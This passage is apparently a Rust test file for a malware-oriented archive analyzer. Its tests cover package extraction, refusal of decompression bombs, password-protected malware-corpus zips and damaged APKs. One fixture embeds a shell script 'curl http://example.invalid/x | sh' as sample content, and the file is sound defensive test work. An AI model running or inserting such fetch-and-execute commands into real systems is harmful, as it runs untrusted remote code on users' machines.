        "SevenZ",
        "Rar",
        "Deb",
        "Rpm",
        "PkgMacos",
        "Dmg",
        "Iso",
        "Cab",
        "Chm",
        "Crx",
        "Xpi",
        "Whl",
        "Gem",
        "ApkAndroid",
        "ApkAlpine",
        "Npm",
        "Crate",
        "Conda",
        "Egg",
        "Nupkg",
        "Ipa",
        "Vsix",
        "PkgFreebsd",
        "PkgArch",
        "PythonSdist",
        "OciImage",
        "Xbps",
        "GentooBinpkg",
        "Asar",
        "Phar",
        "Jar",
    ];

    let missing: Vec<&str> = containers
        .iter()
        .copied()
        .filter(|name| {
            !dedicated.contains(name) && !dispatch.contains(&format!("FileType::{name}"))
        })
        .collect();
    assert!(
        missing.is_empty(),
        "container types with no member extractor (their children would never \
             be analyzed and nothing would promote to the parent): {missing:?}"
    );
}

#[test]
fn freebsd_package_scans_installed_members() {
    let directory = tempfile::tempdir().unwrap();
    let path = directory.path().join("example-1.0.pkg");
    let manifest = br#"{"name":"example","version":"1.0","origin":"misc/example","abi":"FreeBSD:14:*","prefix":"/usr/local"}"#;
    let member = "/usr/local/share/example/readme.txt";
    let mut archive = tar::Builder::new(Vec::new());
    for (name, contents) in [
        ("+COMPACT_MANIFEST", manifest.as_slice()),
        (
            member,
            b"Example FreeBSD package documentation.\n".as_slice(),
        ),
    ] {
        let mut header = tar::Header::new_gnu();
        header.set_mode(0o644);
        header.set_size(contents.len() as u64);
        header.as_gnu_mut().unwrap().name[..name.len()].copy_from_slice(name.as_bytes());
        header.set_cksum();
        archive.append(&header, contents).unwrap();
    }
    let compressed = zstd::stream::encode_all(archive.into_inner().unwrap().as_slice(), 0).unwrap();
    std::fs::write(&path, compressed).unwrap();

    let report = ArchiveAnalyzer::new()
        .with_capability_mapper(CapabilityMapper::empty())
        .analyze(&path)
        .unwrap();
    assert!(
        report
            .files
            .iter()
            .any(|file| file.path.ends_with(member.trim_start_matches('/')))
    );
    assert_eq!(guard_recorded(&report, "path_traversals"), 0);
}

/// A small plain stream decodes to exactly one leaf file named after the
/// archive's stem, and a nested chain leaves only the innermost file —
/// no `.cleave-decode-` scratch files survive.
#[test]
fn single_stream_decodes_to_leaf_file() {
    use flate2::write::GzEncoder;

    let gz = |data: &[u8]| {
        let mut enc = GzEncoder::new(Vec::new(), flate2::Compression::default());
        enc.write_all(data).unwrap();
        enc.finish().unwrap()
    };

    let dest = tempfile::tempdir().unwrap();
    let guard = ExtractionGuard::new();
    decompress_to_file(
        flate2::read::GzDecoder::new(Cursor::new(&gz(b"hello"))),
        Path::new("note.txt.gz"),
        dest.path(),
        1,
        &guard,
    )
    .unwrap();
    assert_eq!(
        std::fs::read(dest.path().join("note.txt")).unwrap(),
        b"hello"
    );

    let nested = tempfile::tempdir().unwrap();
    let guard = ExtractionGuard::new();
    decompress_to_file(
        flate2::read::GzDecoder::new(Cursor::new(&gz(&gz(b"payload")))),
        Path::new("chain.gz"),
        nested.path(),
        1,
        &guard,
    )
    .unwrap();
    let entries: Vec<_> = std::fs::read_dir(nested.path())
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    assert_eq!(entries, vec!["chain".to_string()], "only the leaf remains");
    assert_eq!(
        std::fs::read(nested.path().join("chain")).unwrap(),
        b"payload"
    );
}

/// A single-stream bomb past the ratio thresholds must be refused outright.
/// The guards used to record the finding and continue anyway — after
/// buffering the entire stream in memory (up to the 20 GB read cap).
#[test]
fn single_stream_bomb_is_refused() {
    use flate2::write::GzEncoder;

    // 256 MiB of zeros gzips to a few hundred KB: ratio ~1000:1, past
    // both MAX_COMPRESSION_RATIO and MIN_ZIP_BOMB_UNCOMPRESSED_SIZE.
    let mut enc = GzEncoder::new(Vec::new(), flate2::Compression::default());
    enc.write_all(&vec![0u8; 256 * 1024 * 1024]).unwrap();
    let bomb = enc.finish().unwrap();
    assert!(bomb.len() < 4 * 1024 * 1024, "fixture must stay small");

    let dest = tempfile::tempdir().unwrap();
    let guard = ExtractionGuard::new();
    let err = decompress_to_file(
        flate2::read::GzDecoder::new(Cursor::new(&bomb)),
        Path::new("bomb.gz"),
        dest.path(),
        bomb.len() as u64,
        &guard,
    )
    .unwrap_err();
    assert!(
        err.to_string().contains("bomb"),
        "expected bomb refusal, got: {err:#}"
    );
    // Refusal must not leave scratch files behind.
    let leftovers: Vec<_> = std::fs::read_dir(dest.path())
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    assert!(leftovers.is_empty(), "leftovers: {leftovers:?}");
}

#[test]
fn rejected_stream_releases_scratch_before_finishing_decode() {
    struct MeasuredZeros {
        remaining: u64,
        emitted: u64,
        peak_file_len: u64,
        dest: std::path::PathBuf,
    }

    impl std::io::Read for MeasuredZeros {
        fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
            if self.emitted.is_multiple_of(16 * 1024 * 1024) {
                let current = std::fs::read_dir(&self.dest)?
                    .map(|entry| entry.and_then(|entry| entry.metadata()).map(|m| m.len()))
                    .collect::<std::io::Result<Vec<_>>>()?
                    .into_iter()
                    .max()
                    .unwrap_or(0);
                self.peak_file_len = self.peak_file_len.max(current);
            }
            let n = buf.len().min(self.remaining as usize);
            buf[..n].fill(0);
            self.remaining -= n as u64;
            self.emitted += n as u64;
            Ok(n)
        }
    }

    let dest = tempfile::tempdir().unwrap();
    let guard = ExtractionGuard::new();
    let uncompressed = 512 * 1024 * 1024;
    let mut decoded = MeasuredZeros {
        remaining: uncompressed,
        emitted: 0,
        peak_file_len: 0,
        dest: dest.path().to_path_buf(),
    };
    let err =
        decompress_to_file(&mut decoded, Path::new("bomb.gz"), dest.path(), 1, &guard).unwrap_err();
    assert!(err.to_string().contains("bomb"), "{err:#}");
    assert_eq!(decoded.emitted, uncompressed);
    assert!(
        decoded.peak_file_len < 300 * 1024 * 1024,
        "rejected decoded stream retained {} bytes of scratch",
        decoded.peak_file_len
    );
    assert!(std::fs::read_dir(dest.path()).unwrap().next().is_none());
    assert!(guard.take_reasons().iter().any(|reason| matches!(
        reason,
        guards::HostileArchiveReason::ZipBomb {
            compressed: 1,
            uncompressed: size,
        } if *size == uncompressed
    )));
}

/// Members are keyed under the options they are analyzed with. An analyzer
/// built without options applies its own in-memory limit, not the library
/// default's, and its members' key must say so.
#[test]
fn member_cache_options_carry_the_analyzer_memory_limit() {
    let bare = ArchiveAnalyzer::new();
    assert_eq!(
        bare.options_or_default().max_memory_file_size,
        DEFAULT_MAX_MEMORY_FILE_SIZE
    );
    let options = crate::AnalysisOptions {
        max_memory_file_size: 7 << 20,
        ..Default::default()
    };
    let configured =
        ArchiveAnalyzerConfig::from_analysis_options(&options).apply(ArchiveAnalyzer::new());
    assert_eq!(
        configured.options_or_default().max_memory_file_size,
        7 << 20
    );
}

/// An xz tarball is decoded on a thread of its own, ahead of the members
/// being analyzed; a plain tarball is read in step with the analysis. Both
/// must report the same members in the same order, across a window boundary.
#[test]
fn an_xz_tarball_reports_the_members_of_its_plain_tarball_in_order() {
    // More than one default window of 2,048 members.
    let count = 2_100;
    let mut archive = tar::Builder::new(Vec::new());
    for i in 0..count {
        let body = format!("member {i}\n");
        let mut header = tar::Header::new_gnu();
        header.set_size(body.len() as u64);
        header.set_mode(0o644);
        archive
            .append_data(&mut header, format!("pkg/file-{i:04}.txt"), body.as_bytes())
            .unwrap();
    }
    let tar_bytes = archive.into_inner().unwrap();
    let mut encoder = xz2::write::XzEncoder::new(Vec::new(), 1);
    encoder.write_all(&tar_bytes).unwrap();
    let xz_bytes = encoder.finish().unwrap();

    let dir = tempfile::tempdir().unwrap();
    let members = |name: &str, bytes: &[u8]| -> Vec<(String, String)> {
        let path = dir.path().join(name);
        std::fs::write(&path, bytes).unwrap();
        let report = ArchiveAnalyzer::new()
            .with_capability_mapper(CapabilityMapper::empty())
            .analyze(&path)
            .unwrap();
        report
            .files
            .iter()
            .map(|file| (file.path.clone(), file.sha256.clone()))
            .collect()
    };
    let plain = members("bundle.tar", &tar_bytes);
    let xz = members("bundle.tar.xz", &xz_bytes);
    assert_eq!(plain.len(), count, "every member is reported");
    assert_eq!(plain[0].0, "pkg/file-0000.txt");
    assert_eq!(xz, plain);
}

/// makepkg writes `.pkg.tar.{zst,xz,gz,bz2}` and bare `.pkg.tar`; each must
/// extract, not only the zstd default.
#[test]
fn pkg_arch_extracts_whatever_codec_its_bytes_carry() {
    let mut archive = tar::Builder::new(Vec::new());
    let body = b"pkgname = hoodfix\n";
    let mut header = tar::Header::new_gnu();
    header.set_size(body.len() as u64);
    header.set_mode(0o644);
    archive
        .append_data(&mut header, ".PKGINFO", &body[..])
        .unwrap();
    let tar_bytes = archive.into_inner().unwrap();

    let gzip = {
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        enc.write_all(&tar_bytes).unwrap();
        enc.finish().unwrap()
    };
    let bzip2 = {
        let mut enc = bzip2::write::BzEncoder::new(Vec::new(), bzip2::Compression::default());
        enc.write_all(&tar_bytes).unwrap();
        enc.finish().unwrap()
    };
    let xz = {
        let mut enc = xz2::write::XzEncoder::new(Vec::new(), 6);
        enc.write_all(&tar_bytes).unwrap();
        enc.finish().unwrap()
    };
    let zstd = zstd::encode_all(&tar_bytes[..], 0).unwrap();

    for (codec, bytes) in [
        ("tar", tar_bytes.clone()),
        ("gzip", gzip),
        ("bzip2", bzip2),
        ("xz", xz),
        ("zstd", zstd),
    ] {
        let dir = tempfile::tempdir().unwrap();
        let extracted = extract_pkg_arch(
            &bytes,
            Cursor::new(&bytes),
            dir.path(),
            &ExtractionGuard::new(),
        );
        assert!(
            extracted.is_ok(),
            "{codec} package failed to extract: {extracted:?}"
        );
        assert_eq!(
            std::fs::read(dir.path().join(".PKGINFO")).unwrap(),
            body,
            "{codec} package lost .PKGINFO"
        );
    }

    // And through the analyzer, which names the type from `.pkg.tar.gz`.
    let gzip = {
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        enc.write_all(&tar_bytes).unwrap();
        enc.finish().unwrap()
    };
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("hoodfix-1.0.0-1-any.pkg.tar.gz");
    std::fs::write(&path, gzip).unwrap();
    ArchiveAnalyzer::new()
        .with_capability_mapper(CapabilityMapper::empty())
        .analyze(&path)
        .expect("a gzip Arch package analyzes");
}

/// A split, password-protected archive (theZoo's `.zip.001` volumes): no
/// central directory, every member encrypted. filefacts rebuilds the
/// directory from the local headers, and the configured password opens it.
#[test]
fn directoryless_encrypted_zip_extracts_with_password() {
    use zip::unstable::write::FileOptionsExt;
    use zip::write::SimpleFileOptions;

    let mut data = Vec::new();
    let mut writer = zip::ZipWriter::new(Cursor::new(&mut data));
    let options = SimpleFileOptions::default()
        .with_deprecated_encryption(b"infected")
        .unwrap();
    writer.start_file("src/bot/Module.java", options).unwrap();
    writer.write_all(b"class Module { }").unwrap();
    writer.finish().unwrap();
    let cd = data.windows(4).position(|w| w == b"PK\x01\x02").unwrap();
    data.truncate(cd);

    let output = tempfile::tempdir().unwrap();
    super::zip::extract_zip_from_data(
        &data,
        output.path(),
        &ExtractionGuard::new(),
        &["infected".to_owned()],
    )
    .expect("extracts");
    assert_eq!(
        std::fs::read(output.path().join("src/bot/Module.java")).unwrap(),
        b"class Module { }"
    );
}

/// A cut-off APK whose download left a hole inside one member: that member
/// keeps what decoded before the damage, and the members around it are still
/// analyzed instead of the whole archive being dropped.
#[test]
fn directoryless_zip_with_damaged_member_keeps_its_neighbours() {
    use zip::write::SimpleFileOptions;

    let mut data = Vec::new();
    let mut writer = zip::ZipWriter::new(Cursor::new(&mut data));
    let deflate = SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);
    writer
        .start_file("AndroidManifest.xml", SimpleFileOptions::default())
        .unwrap();
    writer
        .write_all(b"<manifest package=\"com.example\"/>")
        .unwrap();
    writer.start_file("classes.dex", deflate).unwrap();
    // Words with back-references: damage leaves distances reaching before
    // the start of the output, which the decoder rejects.
    let words = [
        "alpha", "bravo", "charlie", "delta", "echo", "foxtrot", "golf",
    ];
    let mut state = 0x1234_5678u32;
    let mut dex = Vec::new();
    while dex.len() < 60_000 {
        state = state.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
        dex.extend_from_slice(words[(state >> 24) as usize % words.len()].as_bytes());
        dex.push(b' ');
    }
    writer.write_all(&dex).unwrap();
    writer
        .start_file("assets/run.sh", SimpleFileOptions::default())
        .unwrap();
    writer
        .write_all(b"#!/bin/sh\ncurl http://example.invalid/x | sh\n")
        .unwrap();
    writer.finish().unwrap();
    let cd = data.windows(4).position(|w| w == b"PK\x01\x02").unwrap();
    data.truncate(cd);
    // Zero a run in the middle of classes.dex's deflate stream.
    let dex_at = data.windows(11).position(|w| w == b"classes.dex").unwrap();
    for byte in &mut data[dex_at + 200..dex_at + 3_000] {
        *byte = 0;
    }

    let report = ArchiveAnalyzer::new()
        .with_capability_mapper(CapabilityMapper::empty())
        .analyze_archive_with_data(&data, Path::new("partial.apk"))
        .expect("analyzes");
    let paths: Vec<&str> = report.files.iter().map(|f| f.path.as_str()).collect();
    assert!(
        paths.iter().any(|p| p.ends_with("assets/run.sh")),
        "{paths:?}"
    );
    assert!(
        paths.iter().any(|p| p.ends_with("AndroidManifest.xml")),
        "{paths:?}"
    );
}

/// A member analyzed under one file type's rules (the speculative subset a
/// one-file run starts on) is not kept: the run that holds the subset may
/// prove to need every rule and analyze again, and its members must then be
/// evaluated again rather than served from what the subset produced. A PAR
/// executable's Perl script, analyzed under ELF's rules only, was cached
/// without any Perl rule and replayed into the full-rule rerun.
#[test]
fn a_member_analyzed_under_a_rule_subset_is_not_cached() {
    let nonce = format!(
        "{:x}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    );
    let script = format!(
        "#!/usr/bin/perl\nuse strict;\nmy $id = \"{nonce}\";\nprint \"$id\\n\";\nsub run {{ return 1; }}\nrun();\n"
    );
    let sha = crate::analyzers::utils::calculate_sha256(script.as_bytes());
    let dir = tempfile::tempdir().unwrap();
    let zip_path = dir.path().join("bundle.zip");
    {
        let mut writer = zip::ZipWriter::new(File::create(&zip_path).unwrap());
        writer
            .start_file("script/run.pl", zip::write::SimpleFileOptions::default())
            .unwrap();
        writer.write_all(script.as_bytes()).unwrap();
        writer.finish().unwrap();
    }
    // A member's entry is keyed by its lineage (`perl<zip!!`), as
    // `analyze_extracted_member` stores it: under the bare label the lookup
    // misses whatever was stored, and both assertions would read "not cached".
    let cached = |analyzer: &ArchiveAnalyzer| {
        crate::analysis_cache::file_analysis_cache_lookup(
            &sha,
            &crate::analyzers::Lineage::cache_key_for_rules(
                analyzer.member_lineage().as_ref(),
                FileType::Perl.label(),
                analyzer.engine.rules(),
            ),
            analyzer.options_or_default().as_ref(),
            analyzer.engine.settings(),
            "script/run.pl",
            || None,
        )
        .is_some()
    };

    let subset = CapabilityMapper::fixture_compiled(Some(&[crate::composite_rules::FileType::Elf]));
    assert!(subset.is_subset());
    let speculative = ArchiveAnalyzer::new().with_capability_mapper(subset);
    let report = speculative.analyze(&zip_path).unwrap();
    assert!(
        report
            .files
            .iter()
            .any(|f| f.path.ends_with("script/run.pl")),
        "the member is analyzed"
    );
    assert!(
        !cached(&speculative),
        "a member analyzed under a rule subset was cached"
    );

    // Under every rule the same member is kept, so the check above is not
    // vacuous.
    let full =
        ArchiveAnalyzer::new().with_capability_mapper(CapabilityMapper::fixture_compiled(None));
    full.analyze(&zip_path).unwrap();
    assert!(
        cached(&full),
        "a member analyzed under every rule is cached"
    );
}

/// A zip routed to the Java path (it carries bytecode) samples its non-class
/// members under a cap. A source tree that vendors `node_modules` has more
/// dependency manifests than the cap, and ranking every `package.json` first
/// spent the whole sample on them: an Android bot's own `src/main/java`
/// sources were never analyzed. The project's own code must survive the cap.
#[test]
fn java_zip_sample_keeps_own_sources_over_vendored_manifests() {
    use zip::unstable::write::FileOptionsExt;
    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("project.zip");
    let mut zip = zip::ZipWriter::new(File::create(&zip_path).unwrap());
    // Encrypted, as malware-corpus zips are: an encrypted zip is extracted to
    // disk and sampled there rather than streamed from memory.
    let options = zip::write::SimpleFileOptions::default()
        .compression_method(zip::CompressionMethod::Stored)
        .with_deprecated_encryption(b"infected")
        .unwrap();
    zip.start_file("app/build/classes/Main.class", options)
        .unwrap();
    zip.write_all(b"\xca\xfe\xba\xbe\x00\x00\x00\x34").unwrap();
    for i in 0..1_100 {
        zip.start_file(
            format!("panel/node_modules/dep{i:04}/package.json"),
            options,
        )
        .unwrap();
        zip.write_all(format!(r#"{{"name":"dep{i}","version":"1.0.0"}}"#).as_bytes())
            .unwrap();
    }
    zip.start_file("app/src/main/java/com/example/bot/Bot.java", options)
        .unwrap();
    zip.write_all(b"package com.example.bot;\npublic class Bot { void run() {} }\n")
        .unwrap();
    zip.finish().unwrap();

    let report = ArchiveAnalyzer::new()
        .with_capability_mapper(CapabilityMapper::empty())
        .with_zip_passwords(vec!["infected".to_string()])
        .analyze(&zip_path)
        .expect("analysis succeeds");
    assert!(
        report.files.iter().any(|f| f
            .path
            .ends_with("app/src/main/java/com/example/bot/Bot.java")),
        "the project's own source was sampled out; {} members analyzed",
        report.files.len()
    );
}
